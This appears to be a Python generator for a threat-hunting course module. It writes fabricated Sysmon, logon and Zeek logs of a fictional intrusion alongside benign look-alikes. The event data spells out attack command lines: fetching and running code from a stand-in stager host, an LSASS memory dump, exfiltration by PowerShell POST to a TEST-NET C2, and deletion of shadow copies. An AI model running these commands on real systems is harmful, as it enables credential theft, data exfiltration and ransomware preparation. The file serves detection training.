#!/usr/bin/env python3
"""Generate the synthetic telemetry for TH-200 Module 02 (seed-free, fully deterministic).

Everything this writes is FABRICATED. It describes ONE synthetic intrusion by the
made-up actor "SCARLET MINNOW" across a tiny corporate estate, plus a benign contrast
host. No malware, payload or C2 is shipped: the "malicious" command lines are benign
strings SHAPED like the real techniques (the encoded PowerShell decodes to a harmless
lab banner; "lsass.dmp" is never created; the C2 flows go to RFC5737 TEST-NET
addresses that resolve to nothing). Addresses are RFC1918 (internal) and RFC5737
TEST-NET (external). Re-running this reproduces data/ byte-for-byte.

Usage:  python3 -I gen_telemetry.py          # writes ../data/*
        python3 -I gen_telemetry.py --stdout  # print a summary, write nothing
"""
import base64
import json
import os
import sys

HERE = os.path.dirname(os.path.abspath(__file__))
DATA = os.path.normpath(os.path.join(HERE, "..", "data"))

DAY = "2025-10-06"

# --- hosts / addresses (RFC1918 internal, RFC5737 TEST-NET "external") -------
FINWKS07 = "FINWKS-07"      # 10.20.5.37  patient zero, user CORP\\mbrown
FILESRV02 = "FILESRV-02"    # 10.20.5.10  file server, lateral-movement target
FINWKS12 = "FINWKS-12"      # 10.20.5.42  BENIGN contrast, user CORP\\alee
C2 = "198.51.100.24"        # SCARLET MINNOW C2 (TEST-NET-2)
STAGER = "203.0.113.80"     # tool/stager host (TEST-NET-3)
CDN = "198.51.100.200"      # benign CDN
NTP = "203.0.113.123"       # benign NTP


def b64_utf16le(text):
    return base64.b64encode(text.encode("utf-16-le")).decode("ascii")


# The "payload" the macro runs. Decodes to a harmless banner, never touches the net.
ENC = b64_utf16le("echo th200-scarlet-minnow-benign-lab-only; exit")
# A fake-but-stable IOC hash so the module can contrast an atomic IOC with a TTP.
PAYLOAD_SHA256 = "SHA256=" + "a1b2c3" + "d4" * 29  # obviously synthetic


def sysmon(ut, comp, user, pid, image, cmd, ppid, pimage, extra=None):
    e = {
        "EventID": 1, "UtcTime": f"{DAY} {ut}", "Computer": comp, "User": user,
        "ProcessId": pid, "Image": image, "CommandLine": cmd,
        "ParentProcessId": ppid, "ParentImage": pimage,
    }
    if extra:
        e.update(extra)
    return e


def logon(ut, comp, eid, ltype, account, src_ip, logon_id):
    return {
        "EventID": eid, "UtcTime": f"{DAY} {ut}", "Computer": comp,
        "LogonType": ltype, "TargetUserName": account,
        "IpAddress": src_ip, "TargetLogonId": logon_id,
        "Status": "0x0" if eid == 4624 else "0xC000006A",
    }


# =============================================================================
# 1) SYSMON process-creation telemetry (EID 1)
# =============================================================================
SYS = []
# ---- FINWKS-07 : SCARLET MINNOW intrusion chain --------------------------
MB = "CORP\\mbrown"
PS = r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"
CMD = r"C:\Windows\System32\cmd.exe"
# baseline / normal morning activity on patient zero (before the lure)
SYS += [
    sysmon("08:01:40.100", FINWKS07, MB, 5120, r"C:\Windows\explorer.exe",
           r"C:\Windows\Explorer.EXE", 980, r"C:\Windows\System32\userinit.exe"),
    sysmon("08:02:11.220", FINWKS07, MB, 5310,
           r"C:\Program Files\Microsoft Office\root\Office16\OUTLOOK.EXE",
           r'"C:\Program Files\Microsoft Office\root\Office16\OUTLOOK.EXE"',
           5120, r"C:\Windows\explorer.exe"),
    sysmon("08:03:05.000", FINWKS07, MB, 5402,
           r"C:\Program Files\Google\Chrome\Application\chrome.exe",
           r'"C:\Program Files\Google\Chrome\Application\chrome.exe"',
           5120, r"C:\Windows\explorer.exe"),
]
# T1566.001 phishing attachment -> T1204.002 user opens doc -> macro
SYS += [
    sysmon("08:04:33.410", FINWKS07, MB, 6012,
           r"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE",
           r'"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE" /n "C:\Users\mbrown\AppData\Local\Temp\Invoice_Q3_2025.doc"',
           5310, r"C:\Program Files\Microsoft Office\root\Office16\OUTLOOK.EXE"),
    # T1059.001 PowerShell + T1027 encoded command, spawned by Office
    sysmon("08:04:51.900", FINWKS07, MB, 6188, PS,
           f"powershell.exe -NoP -NonI -W Hidden -EncodedCommand {ENC}",
           6012, r"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE",
           {"Hashes": PAYLOAD_SHA256}),
    # T1053.005 scheduled task persistence
    sysmon("08:05:10.050", FINWKS07, MB, 6244, r"C:\Windows\System32\schtasks.exe",
           r'schtasks.exe /create /sc minute /mo 15 /tn "OneDriveSync" /tr "powershell -w hidden -nop -c IEX(iwr http://203.0.113.80/s)" /f',
           6188, PS),
    # Discovery burst (T1033 / T1087.002 / T1016 / T1018)
    sysmon("08:05:40.300", FINWKS07, MB, 6301, CMD, r"cmd.exe /c whoami /all",
           6188, PS),
    sysmon("08:06:02.700", FINWKS07, MB, 6330, r"C:\Windows\System32\net.exe",
           r'net.exe group "Domain Admins" /domain', 6301, CMD),
    sysmon("08:06:20.110", FINWKS07, MB, 6351, r"C:\Windows\System32\ipconfig.exe",
           r"ipconfig.exe /all", 6301, CMD),
    sysmon("08:06:45.440", FINWKS07, MB, 6377, r"C:\Windows\System32\net.exe",
           r"net.exe view /all /domain", 6301, CMD),
    # T1105 ingress tool transfer via certutil LOLBIN
    sysmon("08:07:30.900", FINWKS07, MB, 6420, r"C:\Windows\System32\certutil.exe",
           r"certutil.exe -urlcache -split -f http://203.0.113.80/t.bin C:\Users\mbrown\AppData\Local\Temp\t.bin",
           6188, PS),
    # T1003.001 LSASS dump via comsvcs.dll MiniDump (benign-shaped: no dump is written)
    sysmon("08:08:15.000", FINWKS07, MB, 6466, r"C:\Windows\System32\rundll32.exe",
           r"rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump 712 C:\Users\mbrown\AppData\Local\Temp\lsass.dmp full",
           6301, CMD),
    # exfil staging over the C2 channel (T1567.002 / exfil over C2)
    sysmon("08:12:00.250", FINWKS07, MB, 6702, PS,
           r"powershell.exe -nop -c Invoke-WebRequest -Uri https://198.51.100.24/u -Method POST -InFile C:\Users\mbrown\AppData\Local\Temp\arch.7z",
           6188, PS),
    # T1490 inhibit system recovery
    sysmon("08:15:22.600", FINWKS07, MB, 6810, r"C:\Windows\System32\vssadmin.exe",
           r"vssadmin.exe delete shadows /all /quiet", 6301, CMD),
    sysmon("08:15:40.900", FINWKS07, MB, 6822, r"C:\Windows\System32\bcdedit.exe",
           r"bcdedit.exe /set {default} recoveryenabled no", 6301, CMD),
    # T1486 data encrypted for impact (benign-shaped encryptor name + ransom note)
    sysmon("08:16:30.300", FINWKS07, MB, 6901,
           r"C:\Users\mbrown\AppData\Local\Temp\svc-update.exe",
           r"svc-update.exe --target C:\Share --note RESTORE-FILES.txt",
           6188, PS, {"Hashes": PAYLOAD_SHA256}),
]
# ---- FINWKS-12 : BENIGN contrast (look-alikes you must NOT alert on) ------
AL = "CORP\\alee"
SYS += [
    sysmon("08:02:55.100", FINWKS12, AL, 4210, r"C:\Windows\explorer.exe",
           r"C:\Windows\Explorer.EXE", 902, r"C:\Windows\System32\userinit.exe"),
    sysmon("08:03:30.400", FINWKS12, AL, 4288,
           r"C:\Program Files\Microsoft Office\root\Office16\OUTLOOK.EXE",
           r'"C:\Program Files\Microsoft Office\root\Office16\OUTLOOK.EXE"',
           4210, r"C:\Windows\explorer.exe"),
    # legit admin PowerShell (NOT encoded, parent explorer) -> look-alike for #6188
    sysmon("08:10:12.000", FINWKS12, AL, 4455, PS,
           r"powershell.exe Get-ChildItem C:\Users\alee\Documents -Recurse",
           4210, r"C:\Windows\explorer.exe"),
    # legit scheduled task by the OS (TrustedInstaller) -> look-alike for #6244
    sysmon("08:11:05.000", FINWKS12, "NT AUTHORITY\\SYSTEM", 4480,
           r"C:\Windows\System32\schtasks.exe",
           r'schtasks.exe /create /tn "GoogleUpdateTaskMachineCore" /ru SYSTEM /sc daily /tr "C:\Program Files\Google\Update\GoogleUpdate.exe" /f',
           700, r"C:\Windows\servicing\TrustedInstaller.exe"),
    # legit vssadmin LIST (not delete) -> look-alike for #6810
    sysmon("08:13:20.000", FINWKS12, AL, 4502, r"C:\Windows\System32\vssadmin.exe",
           r"vssadmin.exe list shadows", 4210, r"C:\Windows\explorer.exe"),
    # legit certutil hash check against an internal host -> look-alike for #6420
    sysmon("08:14:02.000", FINWKS12, AL, 4530, r"C:\Windows\System32\certutil.exe",
           r"certutil.exe -hashfile C:\Users\alee\Downloads\setup.exe SHA256",
           4210, r"C:\Windows\explorer.exe"),
]


# =============================================================================
# 2) SECURITY / logon telemetry (EID 4624 success, 4625 failure)
# =============================================================================
LOG = []
# benign interactive logons at the start of the day
LOG += [
    logon("08:01:30.000", FINWKS07, 4624, 2, "CORP\\mbrown", "-", "0x3E7A1"),
    logon("08:02:50.000", FINWKS12, 4624, 2, "CORP\\alee", "-", "0x3E7B2"),
]
# T1021.002 lateral movement: mbrown (then stolen admin creds) hit the file server
LOG += [
    logon("08:09:10.000", FILESRV02, 4624, 3, "CORP\\mbrown", "10.20.5.37", "0x8841A"),
    # a couple of failed attempts first (password spray feel), then success as admin
    logon("08:09:40.000", FILESRV02, 4625, 3, "CORP\\administrator", "10.20.5.37", "0x0"),
    logon("08:09:52.000", FILESRV02, 4625, 3, "CORP\\administrator", "10.20.5.37", "0x0"),
    logon("08:10:05.000", FILESRV02, 4624, 3, "CORP\\administrator", "10.20.5.37", "0x8842B"),
]
# benign noise: one fat-fingered password on the contrast host, then success
LOG += [
    logon("08:20:11.000", FINWKS12, 4625, 2, "CORP\\alee", "-", "0x0"),
    logon("08:20:18.000", FINWKS12, 4624, 2, "CORP\\alee", "-", "0x3E7C0"),
    # routine service logon on the file server
    logon("08:00:05.000", FILESRV02, 4624, 5, "NT AUTHORITY\\SYSTEM", "-", "0x3E7"),
]


# =============================================================================
# 3) ZEEK conn.log (TSV) -- network flows
# =============================================================================
ZEEK_HEADER = [
    "#separator \\x09",
    "#set_separator\t,",
    "#empty_field\t(empty)",
    "#unset_field\t-",
    "#path\tconn",
    "#fields\tts\tuid\tid.orig_h\tid.orig_p\tid.resp_h\tid.resp_p\tproto\tservice\tduration\torig_bytes\tresp_bytes\tconn_state",
    "#types\ttime\tstring\taddr\tport\taddr\tport\tenum\tstring\tinterval\tcount\tcount\tstring",
]


def epoch(ut):
    # crude but deterministic: 2025-10-06T<ut>Z seconds-since-midnight offset on a fixed base
    h, m, s = ut.split(".")[0].split(":")
    return 1759708800 + int(h) * 3600 + int(m) * 60 + int(s)  # base = 2025-10-06 00:00:00Z


ZROWS = []


def zrow(ut, oh, op, rh, rp, proto, service, dur, ob, rb, state):
    ZROWS.append("\t".join([
        f"{epoch(ut)}.000000", f"C{len(ZROWS)+1:04d}xZeek", oh, str(op), rh, str(rp),
        proto, service, f"{dur:.3f}", str(ob), str(rb), state,
    ]))


# certutil download of the staged tool (T1105) -> matches Sysmon 08:07:30
zrow("08:07:31", "10.20.5.37", 51044, STAGER, 80, "tcp", "http", 0.412, 342, 51204, "SF")
# T1071.001 HTTPS beacon: regular, low-byte, long-lived callbacks to the C2 every ~5 min
beacon_start = 8 * 3600 + 8 * 60  # 08:08:00
for i in range(12):
    secs = beacon_start + i * 300 + (i % 3) * 7  # light jitter, still obviously periodic
    hh = 8 + (secs // 3600 - 8)
    ut = f"{secs//3600:02d}:{(secs%3600)//60:02d}:{secs%60:02d}"
    zrow(ut, "10.20.5.37", 51100 + i, C2, 443, "tcp", "ssl", 1.05, 712, 540, "SF")
# exfil: one large upload to the C2 (T1567.002) -> matches Sysmon 08:12:00
zrow("08:12:01", "10.20.5.37", 51200, C2, 443, "tcp", "ssl", 9.830, 4718592, 1200, "SF")
# benign contrast flows from FINWKS-12
zrow("08:03:33", "10.20.5.42", 49201, CDN, 443, "tcp", "ssl", 2.10, 1840, 92160, "SF")
zrow("08:05:33", "10.20.5.42", 49205, CDN, 443, "tcp", "ssl", 1.44, 1520, 41030, "SF")
zrow("08:06:00", "10.20.5.42", 123, NTP, 123, "udp", "ntp", 0.002, 48, 48, "SF")
zrow("08:09:00", "10.20.5.42", 49230, CDN, 443, "tcp", "ssl", 3.02, 2110, 128000, "SF")


# =============================================================================
# write out
# =============================================================================
def write():
    os.makedirs(DATA, exist_ok=True)
    with open(os.path.join(DATA, "sysmon.ndjson"), "w") as f:
        for e in sorted(SYS, key=lambda x: x["UtcTime"]):
            f.write(json.dumps(e) + "\n")
    with open(os.path.join(DATA, "security.ndjson"), "w") as f:
        for e in sorted(LOG, key=lambda x: x["UtcTime"]):
            f.write(json.dumps(e) + "\n")
    with open(os.path.join(DATA, "zeek_conn.log"), "w") as f:
        for line in ZEEK_HEADER:
            f.write(line + "\n")
        for r in sorted(ZROWS, key=lambda x: float(x.split("\t")[0])):
            f.write(r + "\n")
        f.write("#close\t2025-10-06-08-30-00\n")


if __name__ == "__main__":
    if "--stdout" in sys.argv:
        print(f"sysmon events: {len(SYS)}  logon events: {len(LOG)}  zeek flows: {len(ZROWS)}")
        print(f"encoded blob decodes to: {base64.b64decode(ENC).decode('utf-16-le')!r}")
    else:
        write()
        print(f"wrote {DATA}/sysmon.ndjson ({len(SYS)}), security.ndjson ({len(LOG)}), "
              f"zeek_conn.log ({len(ZROWS)} flows)")
